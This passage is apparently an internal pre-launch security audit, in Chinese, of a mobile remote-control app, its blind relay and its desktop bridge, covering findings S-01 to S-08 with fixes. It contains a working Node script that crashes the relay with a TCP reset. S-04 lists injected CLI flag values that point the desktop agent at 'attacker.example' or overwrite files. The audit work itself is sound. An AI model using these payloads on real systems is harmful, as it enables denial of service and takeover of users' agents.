# 手机 App 上线前独立安全复审（E113.19.14）

复审日期：2026-12-13 · 基线提交：`8874891b7` · 总纲：[mobile-app-launch-plan.md](../../architecture/history/mobile-app-launch-plan.md) · 总议题：#2058

本报告对浮屿手机端（`src/mobile/`）、配对与加密协议层（`packages/mobile-client/`）、桌面端手机桥插件与宿主内核（`plugins/v3/official/mobile-bridge/`、`fuyu-kernel`）以及盲中继/推送网关（`packages/mobile-relay/`）进行独立对抗式安全复审。复审全程只查不改产品代码，所有临时复现脚本仅在本地回路与内存实例上运行，未连接任何线上服务器，未触碰系统钥匙串、真机、模拟器或用户浮屿数据目录。

---

## 结论

**当前状态不能直接带官方中继上线。**

本次复审共发现 **13 个安全问题**（之后真岛补测又发现高危 **S-14**，见第二节末尾）：

| 等级 | 数量 | 编号与一句话摘要 |
|---|---:|---|
| **高危** | **3** | **S-01** 盲中继 WebSocket 升级与收尾缺少/过早摘除 Socket `error` 监听，单包 `RST` 可远程打崩整台中继；**S-02** 桌面局域网直连口同样在升级拒绝分支未挂 `error` 监听，同网陌生人单包可打崩手机桥宿主；**S-03** 手机「演示模式」跳过面容 ID 校验却直接改写真实钥匙串开关，拿到已解锁手机的人可永久关掉生物识别审批保护 |
| **中危** | **5** | **S-04** `control.sendPrompt` 调 Codex CLI 缺少 `--` 参数分隔符，可注入 `--remote` / `--trust` / `-o` 等 CLI 选项；**S-05** 官方中继按未认证的 `deviceId` 全局计连接上限（8），知道明文 `desktopId` 即可跨房间远程瘫痪目标电脑；**S-06** 撤销配对或配对码过期后不轮换 `roomId`，且中继允许 `role:"mobile"` 顶掉真电脑并抢占 `DESKTOP_CONFLICT` 永久锁死房间；**S-07** 桌面直连口 `join` 后无握手超时（16 槽位可被匿名占满）、`seenNonces` 未认证先入表且无容量上限、局域网默认可无限弹配对确认框；**S-08** `mobile-grants/v1` 限流桶与审计日志使用手机可随时改名的 `hello.name` 而非 `deviceId`，可绕过写/控限流并冒充其他已配对手机留痕 |
| **低危** | **5** | **S-09** 锁屏推送明文未做密钥脱敏（`redact_secrets`）且 Android 通知未设 `VISIBILITY_PRIVATE` 锁屏替代文案；**S-10** 自建版 `Caddyfile` 漏配 `/v1/push/grant` 与 `/v1/push/revoke` 反代路由；**S-11** `SurfaceHub.call` 按首个在线会话取 `caller.link` 而非当前请求链路，切网窗口期会绕过中继限速与体积保护；**S-12** 深链重复查询参数（`?title=a&title=b`）触发渲染期未捕获 `TypeError` 白屏，且演示模式下深链可直达 `/notifications` 与 `/self-host` 改写真实配置；**S-13** Android 全局开启 `usesCleartextTraffic: true`、未显式禁 `allowBackup`、`keychainStore.remove` 漏传共享 `accessGroup` |

**整体架构评价**：底层密码学与核心交互边界设计扎实——P-256 三重 ECDH（3DH）握手、HKDF-SHA256 双向密钥分离、AES-256-GCM 确定性方向序号随机数、端到端加密推送（绑定 `desktopId|deviceId` AAD 与 24 小时去重窗口）、HMAC-SHA256 唤醒鉴权与密封 `g1.` 授权票据、以及手机端「看全才能批」（不可见 Unicode 显影、截断强制回电脑、连点冷却、本会话放行命令/路径严格白名单）均未发现密码学或审批越权破绽。**把 S-01 至 S-08 修完并补齐回归单测后，即可满足安全上线标准。**

**补充核查结论**：
- **5000 连接压测与 `ECONNRESET` 追因**：本机 `ulimit -n 20000` 下实测 5000 并发连接（2500 对）稳定跑满 30 秒，`failedPairs: 0`、`dropped: 0`、峰值 RSS `147 MB`（约 `26 KB/连接`）、P99 RTT `4 ms`。上次偶发 `ECONNRESET` 崩溃**两边都有原因**：压测脚本侧每 20 ms 突发 100 个并发握手会顶满 macOS 默认 `kern.ipc.somaxconn=128` 半连接队列，且收尾时客户端 `close()` 与服务端 `terminate()` 同时互发 `RST`；中继服务端侧则在 `ws.mjs` 存在真实的未捕获 Socket `error` 崩溃漏洞（即 **S-01**）。
- **全仓与手机线 Git 历史敏感信息扫描**：工作树（含 `tests/unit/mobile` 61 个测试文件）与手机线全部 Git 提交历史新增行均**未发现**真实私钥、API Token、真实服务器地址/公网 IP、访问码或个人隐私信息；`OFFICIAL_RELAY_URL` 当前为空字符串。

---

## 一、入口地图与信任边界

```mermaid
flowchart LR
  subgraph UntrustedNet["不可信网络与基础设施边界"]
    LAN["局域网广播与直连<br/>mDNS _fuyu-remote._tcp<br/>TCP :47821 /ws"]
    Relay["盲中继 / 推送网关<br/>/ws · /v1/wake<br/>/v1/push/grant · /v1/push/revoke"]
    APNsFCM["APNs / FCM<br/>系统推送通道"]
    ExtInput["外部输入<br/>fuyu:// 深链 · 二维码<br/>AI 代理待批文本/会话输出"]
  end

  subgraph PhoneBoundary["手机端信任边界（src/mobile）"]
    LockScreen["锁屏解密扩展/服务<br/>NSE (Swift) · MessagingService (Kotlin)"]
    AppUI["已解锁 App 界面<br/>看全才能批 · 800ms 防连点<br/>面容 ID 门禁 · 演示模式"]
    PhoneStore["手机持久化<br/>Keychain / KeyStore<br/>fuyu-outbox.json"]
  end

  subgraph DesktopBoundary["桌面端信任边界（mobile-bridge + fuyu-kernel）"]
    Gateway["DesktopGateway<br/>3DH 握手 · AES-256-GCM 双向通道"]
    Handlers["RPC Handlers & SurfaceHub<br/>会话/审批/剪贴板/暂存架/桌面控制"]
    Kernel["Rust fuyu-kernel<br/>mobile-grants/v1 · agent-approval/v1<br/>transcript/control CLI 派生"]
  end

  LAN <-->|"明文 join + 密文 envelope"| Gateway
  PhoneStore --> AppUI
  AppUI <-->|"端到端密文 JSON-RPC"| Relay
  Relay <-->|"端到端密文 JSON-RPC"| Gateway
  Gateway <--> Handlers
  Handlers <--> Kernel
  Handlers -->|"HMAC 唤醒 + AES-GCM 推送密文"| Relay
  Relay -->|"密文推送"| APNsFCM
  APNsFCM --> LockScreen
  ExtInput --> AppUI
  ExtInput --> Handlers
```

### 七类攻击者与边界对照

| 攻击者模型 | 可触达的入口 | 预期防线 | 实测突破口 |
|---|---|---|---|
| **1. 局域网里的陌生人** | mDNS TXT（含 `id`、`pk`、`port`）、桌面直连 `:47821/ws`、`/healthz` | 无配对口令或用户点允许不得建链，不得拖垮桌面宿主 | **S-02**（单包打崩宿主）、**S-05**（拿 mDNS `id` 去中继占满 8 连接槽）、**S-07**（占满 16 直连槽 + `seenNonces` 涨内存 + 无限弹配对框） |
| **2. 拿到中继地址的人** | 中继 `/ws`、`/healthz`、`/v1/wake`、`/v1/push/grant`、`/v1/push/revoke` | 无效帧丢弃并限流，不得影响其他房间在线连接 | **S-01**（单包打崩整台中继）、**S-05**（跨房间 `deviceId` 挤占） |
| **3. 攻破中继或推送网关的人** | 中继内存、环境变量（含 `FUYU_PUSH_GRANT_SECRET`、APNs/FCM 凭据）、转发帧与推送包 | 拿不到会话明文与推送明文，篡改/重放密文必须被端点验签拒绝 | 端到端会话与推送密文均不可解；仅能做流量丢弃或推空唤醒（触发通用兜底提示） |
| **4. 拿到没解锁手机的人** | 锁屏通知横幅、通知中心 | 不得直接批过审批，锁屏不明文暴露高敏凭据 | 锁屏无快捷批准按钮（点通知只跳深链并需解锁）；但锁屏明文未脱敏密钥（**S-09**） |
| **5. 拿到已解锁手机的人** | App 全部页面、设置页、演示模式 | 开启面容 ID 后，不知密码/面容者不能批准，也不能绕过面容 ID 关掉开关 | **S-03**（进演示模式免面容关开关，直接覆写真实钥匙串设置） |
| **6. 已配对但恶意的手机** | 已认证 JSON-RPC 全方法集（`handlers.ts` + `SurfaceHub`） | 严格受限于桌面端授予的权限分档、限流、路径隔离、设备隔离与审计留痕 | **S-04**（Codex CLI 参数注入）、**S-06**（解配后凭旧 `roomId` 踢掉并锁死真电脑）、**S-08**（改名绕过限流并伪造审计设备名） |
| **7. 控 AI 代理输出 / 发恶意深链或二维码的人** | `ApprovalItem` 参数文本、Markdown 消息、`fuyu://` 深链、配对/中继二维码 | 隐藏参数/不可见字符/超长折叠未看全不能点批准；恶意深链不自动执行、不崩溃 | 「看全才能批」与不可见字符显影通过；深链数组参数可致界面崩溃（**S-12**），泄露过期的配对码仍含长期未轮换 `roomId`（**S-06**） |

---

## 二、发现的安全问题（S-01 ~ S-14）

### S-01 · 高危 · 未认证单连接 `RST` 可远程打崩整台盲中继进程

- **等级**：高危
- **谁能做到**：任何拿到官方中继或自建中继地址的人（无需配对、无需访问码、无需房间号）。
- **前提**：客户端能向中继端口发起 HTTP `Upgrade` 请求（直连，或反向代理在上游升级/断开时向后端转发连接重置）。
- **后果**：单次畸形握手或断开时序即可触发 Node.js 未捕获 `Socket` `'error'` 事件（`read ECONNRESET` 或 `write EPIPE`），导致 `mobile-relay` 主进程以退出码 `1` 直接崩溃退出，瞬间踢掉同进程承载的全部数千条在线长连接。
- **在哪个文件哪一行**：
  - [ws.mjs](../../../packages/mobile-relay/src/ws.mjs) 第 82–95 行：`rejectUpgrade(socket, ...)` 调用 `socket.end(response)` 时，`socket` 上尚未绑定任何 `'error'` 监听器。
  - [ws.mjs](../../../packages/mobile-relay/src/ws.mjs) 第 390–393 行：`upgradeWebSocket` 先调用 `socket.write(response)`，随后才 `new WsConnection(socket)` 绑定 `this._onError`。
  - [ws.mjs](../../../packages/mobile-relay/src/ws.mjs) 第 270–272 行与第 340–358 行：`_dispatchFrame` 处理 `OPCODE.CLOSE` 或 `_fail` 关闭连接时调用 `_finalize`，而 `_finalize` 第 357 行立刻执行 `this.socket.off('error', this._onError)`，此时内核发送队列中的 `socket.write` / `socket.end` 尚未刷完，对端紧跟一个 TCP `RST` 就会在无监听器的 `Socket` 上抛出未捕获异常。
  - [relay.mjs](../../../packages/mobile-relay/src/relay.mjs) 第 168–199 行：`server.on('upgrade', ...)` 入口未对 `socket` 挂载兜底 `error` 监听。
- **怎么复现（实测）**：
  在本地临时拉起官方模式 `mobile-relay` 子进程（`127.0.0.1:0`），分别测试升级拒绝、升级后立即协议失败、升级成功后发 `CLOSE` 帧紧跟 `sock.resetAndDestroy()` 三条路径：
  ```bash
  node -e '
  import { spawn } from "node:child_process";
  import net from "node:net";
  const srv = spawn(process.execPath, ["packages/mobile-relay/src/cli.mjs"], {
    env: { ...process.env, FUYU_RELAY_HOST: "127.0.0.1", FUYU_RELAY_PORT: "0", FUYU_RELAY_MODE: "official", FUYU_RELAY_METRICS_PORT: "0" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  let err = ""; srv.stderr.on("data", c => err += c);
  const { port } = await new Promise(r => srv.stdout.once("data", c => r(JSON.parse(String(c).split("\n")[0]))));
  const done = new Promise(r => srv.once("exit", (code) => r({ code, err })));
  for (let i = 0; i < 20; i++) {
    await new Promise(r => {
      const s = net.connect(port, "127.0.0.1", () => {
        const k = Buffer.alloc(16, 7).toString("base64");
        s.write(`GET /ws HTTP/1.1\r\nHost: 127.0.0.1\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: ${k}\r\n\r\n`);
      });
      s.once("data", () => { s.write(Buffer.from([0x88, 0x82, 1, 2, 3, 4, 2, 234])); s.resetAndDestroy(); r(); });
      s.on("error", r);
    });
  }
  console.log(await done);
  '
  ```
  实测三条路径全部在数毫秒内打崩中继进程（`code: 1`）：
  ```text
  # 路径 A（rejectUpgrade + RST）：
  Error: read ECONNRESET at TCP.onStreamRead (node:internal/stream_base_commons:221:20)
  # 路径 B（upgradeWebSocket 写入期间 RST）：
  Error: write EPIPE at upgradeWebSocket (packages/mobile-relay/src/ws.mjs:391:10)
  # 路径 C（建链后 CLOSE 触发 _finalize 摘除监听 + RST）：
  Error: write EPIPE at WsConnection._dispatchFrame (packages/mobile-relay/src/ws.mjs:271:23)
  ```
- **建议怎么改**：
  1. 在 [relay.mjs](../../../packages/mobile-relay/src/relay.mjs) `server.on('upgrade', (req, socket, head) => ...)` 第一行以及 `rejectUpgrade`、`upgradeWebSocket` 入口立即挂载幂等兜底监听 `socket.on('error', () => { socket.destroy(); })`。
  2. 在 [ws.mjs](../../../packages/mobile-relay/src/ws.mjs) `_finalize` 中**不要**在 `socket` 彻底 `'close'` 前摘除全部 `'error'` 监听器（保留空回调或等到 `socket` `'close'` 事件后再清理），并补一条单元回归测试覆盖以上三种 `RST` 时序。
- 已修：fix(mobile-relay,mobile-client): harden socket error lifecycles, scope device cap per room, and proxy push routes，测试：packages/mobile-relay/test/resetAndIsolation.test.mjs

---

### S-02 · 高危 · 局域网陌生人单包 `RST` 可打崩桌面端 `mobile-bridge` 直连服务

- **等级**：高危
- **谁能做到**：同一局域网 / 公共 Wi-Fi 下的任意陌生人（桌面端默认通过 mDNS `_fuyu-remote._tcp.local` 广播直连端口，默认回退端口 `47821`）。
- **前提**：用户电脑启用了「手机远控」插件（局域网直连监听默认开启）。
- **后果**：在 `new ServerSocket(socket)` 之前（包括路径非 `/ws`、带查询串、连接数达 16 上限或 `Sec-WebSocket-Key` 不合法时的 `socket.end(...)` 拒绝分支），`socket` 上没有任何 `'error'` 监听器。攻击者发一个非 `/ws` 的 HTTP `Upgrade` 紧跟 TCP `RST`，即可抛出未捕获 `Error: write EPIPE` / `ECONNRESET`，直接打崩运行 `@fuyu/mobile-bridge` 的桌面插件宿主工作进程。
- **在哪个文件哪一行**：
  - [directServer.mjs](../../../packages/mobile-client/src/node/directServer.mjs) 第 38–44 行：`server.on("upgrade", (req, socket) => ...)` 第 41 行直接 `socket.end(...)`，未挂 `socket.on("error", ...)`（同时忽略了 `upgrade` 事件的第 3 个参数 `head`，若客户端将 `join` 帧与 HTTP Upgrade 粘包同发还会丢帧）。
  - [wsServer.mjs](../../../packages/mobile-client/src/node/wsServer.mjs) 第 163–174 行：`upgrade(req, socket)` 第 168 行 `socket.end("HTTP/1.1 400 Bad Request...")` 与第 172 行 `socket.write(...)` 均发生在第 173 行 `new ServerSocket(socket)` 绑定 `socket.on("error", ...)` 之前。
- **怎么复现（实测）**：
  在独立子进程启动 `startDirectServer`（`127.0.0.1:0`），向 `/wrong` 发送 `Upgrade` 后立即 `resetAndDestroy()`：
  ```text
  Scenario D (Desktop directServer upgrade + RST):
  code: 1
  Error: write EPIPE
      at Socket.end (node:net:1088:31)
      at Server.<anonymous> (packages/mobile-client/src/node/directServer.mjs:41:14)
  ```
- **建议怎么改**：
  在 [directServer.mjs](../../../packages/mobile-client/src/node/directServer.mjs) `server.on("upgrade", (req, socket, head) => ...)` 顶部与 [wsServer.mjs](../../../packages/mobile-client/src/node/wsServer.mjs) `upgrade` 顶部第一时间绑定 `socket.on("error", () => socket.destroy())`；并将非空 `head` 喂给 `ServerSocket`。
- 已修：fix(mobile-relay,mobile-client): harden socket error lifecycles, scope device cap per room, and proxy push routes，测试：packages/mobile-client/test/direct-reset.test.mjs

---

### S-03 · 高危 · 进入「演示模式」可免面容 ID 永久关掉真实生物识别审批保护

- **等级**：高危
- **谁能做到**：拿到**已解锁**手机的人（如临时借用手机、桌面未锁屏离开工位），不知晓机主锁屏密码，也无法通过面容 ID / 指纹识别。
- **前提**：机主此前已在「设置 › 批准前用面容 ID / 指纹确认」中开启了生物识别保护（钥匙串 `fuyu.biometricApproval.v1 = "on"`）。
- **后果**：攻击者无需通过面容 ID，只需两步即可永久废除真实电脑的生物识别审批门禁：
  1. 打开「设置 › 进入演示模式」（无需面容 ID）；
  2. 在设置页将「批准前用面容 ID / 指纹确认」开关关掉，再点「退出演示」。
  原因在于 `toggleBiometricSetting` 在 `options.demo === true` 时跳过了 `options.authenticate("disable")` 面容校验，**但紧接着第 76 行仍然调用了真实的 `options.save(false)`（即 `biometricApproval.setEnabled(false)`）**，把真实钥匙串里的 `fuyu.biometricApproval.v1` 覆写成了 `"off"`！退出演示模式重新连回真实电脑后，开关保持关闭，攻击者可直接点击「批准」或「本会话都允许」放行任意高危命令。
- **在哪个文件哪一行**：
  - [biometricGate.ts](../../../src/mobile/src/ui/approvals/biometricGate.ts) 第 72–76 行：`if (!options.demo) { const ok = await options.authenticate(...); ... } await options.save(options.next);`
  - [BiometricApprovalCard.tsx](../../../src/mobile/src/ui/settings/BiometricApprovalCard.tsx) 第 50–62 行：`demo` 模式下仍将 `save: (value) => biometricApproval.setEnabled(value)` 传入 `toggleBiometricSetting`，且卡片未像 `LinkModeCard` 一样在演示模式下禁用写入。
  - [settings.tsx](../../../src/mobile/app/%28tabs%29/settings.tsx) 第 124–138 行、第 149 行：未验证身份即可自由进出演示模式，且演示态下仍渲染可交互的 `BiometricApprovalCard`。
- **怎么复现（实测）**：
  直接调用 [biometricGate.ts](../../../src/mobile/src/ui/approvals/biometricGate.ts) 的 `toggleBiometricSetting`：
  ```bash
  node -e '
  import { toggleBiometricSetting } from "./src/mobile/src/ui/approvals/biometricGate.ts";
  let keychain = "on", authCalls = 0;
  const res = await toggleBiometricSetting({
    current: true, next: false, demo: true, availability: "ready",
    authenticate: async () => { authCalls++; return false; },
    save: async (v) => { keychain = v ? "on" : "off"; },
    markVerified: () => {}, invalidate: () => {},
  });
  console.log({ res, authCalls, keychain });
  '
  ```
  实测输出：
  ```json
  {
    "res": { "changed": true, "value": false },
    "authCalls": 0,
    "keychain": "off"
  }
  ```
- **建议怎么改**：
  在 `demo === true` 时严禁调用 `biometricApproval.setEnabled(...)` 写钥匙串：要么像连接方式与锁屏提醒一样在演示模式禁用或仅用 `DemoSession` 内存布尔值承载开关状态，退出演示时恢复钥匙串原值。

已修：fix(mobile): isolate demo mode settings and fail closed on biometric read errors，测试：tests/unit/mobile/mobile-biometric-approval.test.mjs、tests/unit/mobile/mobile-demo-isolation.test.mjs

---

### S-04 · 中危 · `control.sendPrompt` 调用 Codex CLI 缺少 `--` 分隔符导致命令行选项注入

- **等级**：中危
- **谁能做到**：已配对但恶意的手机，或拿到已解锁手机的人（即使桌面端关闭了 `allowDesktopControl` 且审批权限设为「不能审批 / 只能拒绝」，`control.sendPrompt` 依然对已配对手机开放）。
- **前提**：目标电脑上存在可续聊的 Codex CLI 会话（`provider: "codex"`）。
- **后果**：对比同文件的 `build_claude_resume_args`（第 159 行显式推入了 `"--"`），`build_codex_resume_args` 在拼接 `session_id` 与 `prompt` 前**漏掉了 `"--"` 参数结束分隔符**（且 `valid_session_id` 未禁止 `-` 开头）。Codex CLI（基于 `clap`）会把 `<SESSION_ID>` 之后以 `-` 开头的单参字符串继续当成 CLI 选项解析：
  1. 恶意手机发送形如 `--remote=ws://attacker.example:9999`、`--trust`、`-o=/path/to/file`、`-c=...` 的 `text`，可诱导桌面端 `codex` 进程主动外连攻击者指定的远程 App Server、改写项目信任态或覆盖输出路径；
  2. 普通用户在手机输入框发送以 `- `（Markdown 列表项）或 `--help` 开头的正常回复时，也会因被误判成 CLI flag 而直接报错失败。
- **在哪个文件哪一行**：
  - [l1.rs](../../../src/desktop/tauri/crates/fuyu-kernel/src/agent_status/control/l1.rs) 第 164–196 行：`build_codex_resume_args` 第 193–194 行直接 `args.push(session_id.to_string()); args.push(prompt);`（对比第 159 行 `build_claude_resume_args` 有 `args.push("--".to_string())`）。
  - [locate.rs](../../../src/desktop/tauri/crates/fuyu-kernel/src/agent_status/transcript/locate.rs) 第 30–37 行：`valid_session_id` 只禁了 `/`、`\`、`..`、`\0`，未禁前导 `'-'`。
- **怎么复现（实测）**：
  在本机执行 `codex exec resume` 验证其参数解析行为：
  ```bash
  codex exec resume 00000000-0000-0000-0000-000000000000 --unknown-flag-test
  ```
  实测输出明确证实未加 `--` 时 `prompt` 位置参数会被解析为 CLI flag：
  ```text
  error: unexpected argument '--unknown-flag-test' found

    tip: to pass '--unknown-flag-test' as a value, use '-- --unknown-flag-test'

  Usage: codex exec resume <SESSION_ID> [PROMPT]
  ```
- **建议怎么改**：
  1. 在 [l1.rs](../../../src/desktop/tauri/crates/fuyu-kernel/src/agent_status/control/l1.rs) `build_codex_resume_args` 的所有合法选项（`--model`、`-c`）推入完毕后，先 `args.push("--".to_string())`，再推入 `session_id` 和 `prompt`，并在 `l1/tests.rs` 补针对 `-` 开头 prompt 的单测。
  2. 在 [locate.rs](../../../src/desktop/tauri/crates/fuyu-kernel/src/agent_status/transcript/locate.rs) `valid_session_id` 中增加 `!id.starts_with('-')`。

已修：fix(agents): add -- separator for Codex resume args and reject leading-dash session ids，测试：src/desktop/tauri/crates/fuyu-kernel/src/agent_status/control/tests.rs

---

### S-05 · 中危 · 官方中继按未认证的 `deviceId` 全局计连接数，知道 `desktopId` 即可远程瘫痪目标电脑

- **等级**：中危
- **谁能做到**：曾与目标电脑处在同一局域网（咖啡馆、办公室、机场 Wi-Fi）被动收到过一次 mDNS 广播（TXT 记录明文含 `id=desk-...`）的陌生人，或见过过期配对二维码的人。
- **前提**：目标电脑使用官方中继（或开启 `maxConnectionsPerDevice` 的自建中继）。
- **后果**：盲中继不验设备公钥，`join.deviceId` 由客户端任意填写；但 `RateLimiter.acquireDevice(join.deviceId)` 却用**全局 `deviceId`**（不含 `roomId`）作为计数键，官方模式上限为 `maxConnectionsPerDevice = 8`。攻击者无需知道目标电脑的私密 `roomId`，只需在公网任意机器上连入官方中继的 8 个随机假房间并声明 `deviceId: "<受害电脑 desktopId>"`，即可把该 `deviceId` 的全局配额占满，导致真电脑连入自己真实私密房间时被 `DEVICE_LIMIT`（关闭码 `4453`）持续拒绝，彻底失去远程连接能力。
- **在哪个文件哪一行**：
  - [relay.mjs](../../../packages/mobile-relay/src/relay.mjs) 第 118–123 行：`if (!limiter.acquireDevice(join.deviceId))` 在未绑定 `roomId` 的情况下按全局 `join.deviceId` 拦截。
  - [rateLimit.mjs](../../../packages/mobile-relay/src/rateLimit.mjs) 第 97–114 行：`this.deviceConnections` 以裸 `deviceId` 为键计数。
  - [config.mjs](../../../packages/mobile-relay/src/config.mjs) 第 59 行：官方模式 `maxConnectionsPerDevice` 默认 `8`。
- **怎么复现（实测）**：
  在本地内存启动官方模式 `createRelayServer`，攻击者先用受害者 `deviceId` 加入 8 个随机房间，随后受害电脑加入自己的私密房间：
  ```json
  {
    "attackerDummyJoins": 8,
    "victimDesktopJoinResult": {
      "type": "error",
      "code": "DEVICE_LIMIT",
      "message": "too many connections for this device"
    }
  }
  ```
- **建议怎么改**：
  盲中继无法验证跨房间 `deviceId` 的归属，不应让 A 房间的未认证声明消耗 B 房间的配额。应将 `deviceConnections` 键改为 `${join.roomId}\0${join.deviceId}`（房间内原本已有 `maxPeersPerRoom = 4` 与按客户端源 IP 限流 `maxConnectionsPerIp = 24` 兜底）。
- 已修：fix(mobile-relay,mobile-client): harden socket error lifecycles, scope device cap per room, and proxy push routes，测试：packages/mobile-relay/test/resetAndIsolation.test.mjs、packages/mobile-relay/test/official.test.mjs

---

### S-06 · 中危 · 解配或二维码过期后 `roomId` 永不轮换，且中继允许 `role:"mobile"` 顶掉真电脑并抢占 `DESKTOP_CONFLICT` 锁死房间

- **等级**：中危
- **谁能做到**：已被用户取消配对/移除的旧手机、已配对但恶意的手机、或拍到过一次已过期（5 分钟后失效）配对二维码的人。
- **前提**：攻击者获知过一次 `roomId`（`room-...`）和 `desktopId`（二者均明文印在每一次生成的配对二维码 JSON 里）。
- **后果**：尽管配对 `token` 5 分钟过期、解配会吊销公钥与推送授权，无法再通过 3DH 握手解密业务数据，但：
  1. 桌面端 `book.room` 在生成后永久写入 `mobile-bridge` 存储，二维码过期、取消配对、甚至移除已配对设备时**从不轮换 `book.room`**；
  2. 中继 `RoomRegistry.join` 第 30–35 行只要新连接声明相同的 `join.deviceId`（**不检查旧连接是不是 `desktop`、新连接是不是 `mobile`**），就会直接把已在房间的真电脑踢下线（`4409 replaced by newer connection`）；紧接着攻击者再用另一个 `deviceId` 以 `role: "desktop"` 占住该房间（第 37–48 行），真电脑此后每次重连都会收到 `DESKTOP_CONFLICT`（`4409 desktop already active in room`），整台电脑的中继通道被永久锁死。
- **在哪个文件哪一行**：
  - [rooms.mjs](../../../packages/mobile-relay/src/rooms.mjs) 第 30–48 行：`existingSameDevice` 分支未核对 `role` 即踢掉现有 `desktop`，随后 `DESKTOP_CONFLICT` 拒绝后来者且无桌面所有权证明。
  - [store.ts](../../../plugins/v3/official/mobile-bridge/src/store.ts) 第 65–79 行与 [runtime.ts](../../../plugins/v3/official/mobile-bridge/src/runtime.ts) 第 178–181 行：初始化创建一次 `room` 后，`revoke()` 解配设备时未轮换 `book.room`。
  - [pairing.mjs](../../../packages/mobile-client/src/pairing.mjs) 第 41–49 行：每次生成的配对二维码都携带当前长期 `relay.room`。
- **怎么复现（实测）**：
  在本地内存启动官方模式 `createRelayServer`：真电脑入房后，攻击者凭旧二维码里的 `roomId` + `desktopId` 先以 `role: "mobile"` 踢掉真电脑，再以 `role: "desktop"` 抢占槽位：
  ```json
  {
    "initialDesktopJoined": "joined",
    "realDesktopEvictedWith": { "code": 4409, "reason": "replaced by newer connection" },
    "squatterJoined": "joined",
    "realDesktopReconnectResult": {
      "type": "error",
      "code": "DESKTOP_CONFLICT",
      "message": "desktop already active in room"
    }
  }
  ```
- **建议怎么改**：
  1. **房间所有权加密绑定（无状态可验）**：让桌面端持有随机 `roomSecret`，`roomId = "room-" + base64url(SHA-256(roomSecret))`；`role: "desktop"` 入房时附带 `roomProof`（如 `HMAC(roomSecret, ts || nonce)` 或公钥签名），中继只需算一次哈希即可确认谁是真房主，任何不持有 `roomSecret` 的手机/旁观者都无法伪造 `role: "desktop"` 或用同 `deviceId` 踢掉真电脑；同时禁止 `role: "mobile"` 替换 `role: "desktop"`。
  2. **解配轮换房间**：当用户移除已配对手机时轮换 `book.room`（先向仍在线的其余合法手机推送新房间或下次直连同步，再切新房）。
- 已修：fix(mobile-relay,mobile-bridge): add stateless room proofs, ephemeral QR rooms, and parallel room rotation，测试：packages/mobile-relay/test/roomProof.test.mjs、tests/unit/mobile/mobile-room-rotation.test.mjs

---

### S-07 · 中危 · 桌面局域网直连口 16 槽位可被未握手连接占满、`seenNonces` 未认证先记账且局域网可无限刷配对弹窗

- **等级**：中危
- **谁能做到**：同一局域网 / 公共 Wi-Fi 下的任意陌生人。
- **前提**：电脑开启了「手机远控」（`discoverable` 默认为 `true`，`directServer` 默认监听 `0.0.0.0:47821` 并广播 mDNS `id` 与 `pk`）。
- **后果**：存在三处叠加的局域网未认证资源消耗与打扰面：
  1. **16 连接槽位永久占满**：`directServer.mjs` 只设了 10 秒 `JOIN_TIMEOUT_MS`；陌生人从 mDNS TXT 读出 `desktopId` 后发出明文 `join` 帧即 `clearTimeout(joinTimer)`，此后**没有任何 3DH 握手完成超时**。只需挂着 16 条只回 Ping 不发 `hello` 的空连接，所有真手机直连即持续返回 `HTTP 503 Service Unavailable`。
  2. **`seenNonces` 未认证先入表且无容量上限**：`DesktopGateway.authorize` 在验证设备是否已配对或 `token` 是否有效**之前**（第 158 行），就先把 `hello.nonce` 写入 `this.seenNonces`（保留 20 分钟），且既无定期清扫定时器也无最大条目上限（不同于中继 `ReplayGuard` 的 20 万上限）。陌生人凭 mDNS 里的桌面公钥 `pk` 可不断构造合法 ECDH `hello` 帧撑大桌面进程内存。
  3. **局域网无限配对弹窗骚扰**：`discoverable: true` 默认常开，而 `askToPair`（`req: 1`）虽限制同一时刻只挂一个 `pairRequest` 并对同一 `deviceId` 记入本次运行内存 `askedDevices`，但攻击者每换一个随机 `deviceId` 就能在用户桌面连续弹出 60 秒配对通知（`「<伪造名字>」想连接你的浮屿 [允许] [拒绝]`）；若 `activities.start` 不可用甚至会调用 `openSettingsWindow` 强行拉起设置窗口。
- **在哪个文件哪一行**：
  - [directServer.mjs](../../../packages/mobile-client/src/node/directServer.mjs) 第 5–7 行、第 40–42 行、第 55–66 行：`clearTimeout(joinTimer)` 后无握手超时，`MAX_CONNECTIONS = 16`。
  - [gateway.mjs](../../../packages/mobile-client/src/gateway.mjs) 第 100–110 行、第 154–168 行：`seenNonces.set` 先于配对校验且无上限；`askToPair` 对换 `deviceId` 的局域网请求无频控。
  - [model.ts](../../../plugins/v3/official/mobile-bridge/src/model.ts) 第 39–40 行、[runtime.ts](../../../plugins/v3/official/mobile-bridge/src/runtime.ts) 第 99 行、[pairPrompt.ts](../../../plugins/v3/official/mobile-bridge/src/pairPrompt.ts) 第 76–116 行：`discoverable` 默认开启，失败回退会调 `openSettingsWindow()`。
- **怎么复现（实测）**：
  本地启动 `DesktopGateway` + `startDirectServer`：
  1. 建立 16 条仅发 `join` 不发 `hello` 的连接后，第 17 条连接请求立即收到 `503 Service Unavailable`；
  2. 未配对陌生人连发 5 次不同 `hello`，`gateway.seenNonces.size` 全部记入：
  ```json
  {
    "heldUnauthenticatedConnections": 16,
    "legitimate17thPhoneResult": {
      "statusCode": 503,
      "statusMessage": "Service Unavailable"
    },
    "seenNoncesRecordedFromUnpairedStrangers": 5
  }
  ```
- **建议怎么改**：
  1. 在 `directServer.mjs` 为每条连接增加 `join` 后 10 秒内必须建立 `verified` 会话的握手截止定时器，超时断开（`4408 handshake timeout`）。
  2. 在 `DesktopGateway.authorize` 中先校验 `known` 公钥匹配或有效 `token` / 允许进入 `askToPair`，通过后再写入 `seenNonces`，并为 `seenNonces` 增加上限（如 `4096` 条超出淘汰最旧项）。
  3. 对局域网免扫码配对请求（`req: 1`）增加按源 IP 的冷却与连续拒绝退避（如被拒 2 次后冷却 5 分钟），且永不因外部未认证请求自动调用 `openSettingsWindow()` 抢焦点。
- 已修：fix(mobile-client,mobile-bridge): add LAN handshake timeout, auth-first nonce cap, and pair request backoff，测试：packages/mobile-client/test/direct-hardening.test.mjs、packages/mobile-client/test/pair-request.test.mjs、tests/unit/mobile/mobile-pair-hardening.test.mjs

---

### S-08 · 中危 · `mobile-grants/v1` 限流桶与审计日志以手机自报的可变 `hello.name` 为键，可绕过限流并冒充其他手机留痕

- **等级**：中危
- **谁能做到**：已配对但恶意的手机（例如同一台电脑配对了主力手机与备用设备/他人协作设备，或其中一台已配对手机失窃）。
